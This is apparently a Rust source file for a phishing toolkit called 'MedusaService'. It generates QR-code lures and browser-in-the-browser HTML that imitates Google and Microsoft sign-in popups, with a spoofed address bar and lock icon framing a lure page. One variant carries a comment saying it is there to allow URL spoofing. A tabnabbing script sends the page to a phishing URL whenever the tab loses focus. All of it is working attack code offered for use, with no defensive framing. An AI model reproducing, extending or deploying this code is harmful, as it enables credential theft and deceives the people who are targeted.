use anyhow::Result;
use qrcode::QrCode;
use image::ImageEncoder;

#[derive(Clone)]
pub struct MedusaService;

impl MedusaService {
    pub fn new() -> Self {
        Self
    }

    pub fn generate_qr_code(&self, url: &str) -> Result<Vec<u8>> {
        let code = QrCode::new(url)?;
        
        // Manual Rendering to Byte Buffer
        // Avoids `image` crate version conflicts by not using `code.render()`
        
        let scale = 10; // 1 module = 10 pixels
        let border = 4; // 4 modules border
        let width = code.width();
        let total_width = (width + border * 2) * scale;
        
        let mut pixels = vec![255u8; total_width * total_width]; // Initialize white
        
        // Iterate through modules
        for y in 0..width {
            for x in 0..width {
                let color = code[(x, y)];
                if let qrcode::Color::Dark = color {
                    // Draw black block
                    let start_x = (x + border) * scale;
                    let start_y = (y + border) * scale;
                    
                    for iy in 0..scale {
                        for ix in 0..scale {
                            let idx = (start_y + iy) * total_width + (start_x + ix);
                            if idx < pixels.len() {
                                pixels[idx] = 0; // Black
                            }
                        }
                    }
                }
            }
        }
        
        // Write to PNG
        let mut buffer = Vec::new();
        let encoder = image::codecs::png::PngEncoder::new(&mut buffer);
        encoder.write_image(
            &pixels,
            total_width as u32,
            total_width as u32,
            image::ColorType::L8, // Grayscale 8-bit
        )?;
        
        Ok(buffer)
    }

    pub fn generate_bitb_html(&self, target_url: &str, provider: &str) -> String {
        let (title, icon) = match provider {
            "google" => ("Sign in with Google", "https://www.google.com/favicon.ico"),
            "microsoft" => ("Sign in to your account", "https://aadcdn.msauth.net/shared/1.0/content/images/favicon_a_eupayfgghqiai7k9sol6lg2.ico"),
             _ => ("Secure Login", ""),
        };

        // Simplified BitB Template
        // In reality, this needs complex CSS to look perfect.
        format!(r#"
<!DOCTYPE html>
<html>
<head>
<title>{}</title>
<link rel="icon" href="{}">
<style>
  body {{ margin: 0; padding: 0; background: rgba(0,0,0,0.5); font-family: sans-serif; height: 100vh; display: flex; align_items: center; justify-content: center; }}
  .window {{ width: 500px; height: 600px; background: white; border-radius: 8px; box-shadow: 0 4px 20px rgba(0,0,0,0.4); display: flex; flex-direction: column; overflow: hidden; }}
  .titlebar {{ background: #f1f3f4; padding: 6px 10px; display: flex; align-items: center; border-bottom: 1px solid #dadce0; }}
  .traffic-lights {{ display: flex; gap: 6px; margin-right: 15px; }}
  .light {{ width: 12px; height: 12px; border-radius: 50%; }}
  .close {{ background: #ff5f56; }} .min {{ background: #ffbd2e; }} .max {{ background: #27c93f; }}
  .url-bar {{ flex: 1; background: white; padding: 4px 10px; border-radius: 14px; border: 1px solid #f1f3f4; font-size: 13px; color: #202124; display: flex; align-items: center; }}
  .lock {{ width: 12px; height: 12px; margin-right: 8px; fill: #5f6368; }}
  iframe {{ flex: 1; border: none; }}
</style>
</head>
<body>
  <div class="window">
     <div class="titlebar">
        <div class="traffic-lights">
           <div class="light close"></div><div class="light min"></div><div class="light max"></div>
        </div>
        <div class="url-bar">
           <svg class="lock" viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z"/></svg>
           {}
        </div>
     </div>
     <iframe src="{}"></iframe>
  </div>
</body>
</html>
        "#, title, icon, target_url, target_url) 
    }
    
    // Corrected BitB logic to allow spoofing
    pub fn generate_bitb_html_advanced(&self, fake_url: &str, real_lure_url: &str) -> String {
         format!(r#"
<!DOCTYPE html>
<html>
<head>
<style>
  body {{ margin: 0; padding: 0; background: rgba(0,0,0,0.5); font-family: sans-serif; height: 100vh; display: flex; align-items: center; justify-content: center; }}
  .window {{ width: 500px; height: 600px; background: white; border-radius: 8px; box-shadow: 0 4px 20px rgba(0,0,0,0.4); display: flex; flex-direction: column; overflow: hidden; }}
  .titlebar {{ background: #f1f3f4; padding: 6px 10px; display: flex; align-items: center; border-bottom: 1px solid #dadce0; }}
  .traffic-lights {{ display: flex; gap: 6px; margin-right: 15px; }}
  .light {{ width: 12px; height: 12px; border-radius: 50%; }}
  .close {{ background: #ff5f56; }} .min {{ background: #ffbd2e; }} .max {{ background: #27c93f; }}
  .url-bar {{ flex: 1; background: white; padding: 4px 10px; border-radius: 14px; border: 1px solid #f1f3f4; font-size: 13px; color: #202124; display: flex; align-items: center; }}
  .lock {{ width: 12px; height: 12px; margin-right: 8px; fill: #5f6368; }}
  iframe {{ flex: 1; border: none; }}
</style>
</head>
<body>
  <div class="window">
     <div class="titlebar">
        <div class="traffic-lights">
           <div class="light close"></div><div class="light min"></div><div class="light max"></div>
        </div>
        <div class="url-bar">
           <svg class="lock" viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z"/></svg>
           {}
        </div>
     </div>
     <iframe src="{}"></iframe>
  </div>
</body>
</html>
        "#, fake_url, real_lure_url)
    }

    pub fn generate_tabnabbing_script(&self, phishing_url: &str) -> String {
        format!(r#"
            var originalTitle = document.title;
            var isPhishing = false;
            
            window.addEventListener('blur', function() {{
                if (!isPhishing) {{
                    isPhishing = true;
                    // Change favicon/title to attract attention?
                    // Redirect parent to phishing page
                    window.location.href = "{}";
                }}
            }});
        "#, phishing_url)
    }
}
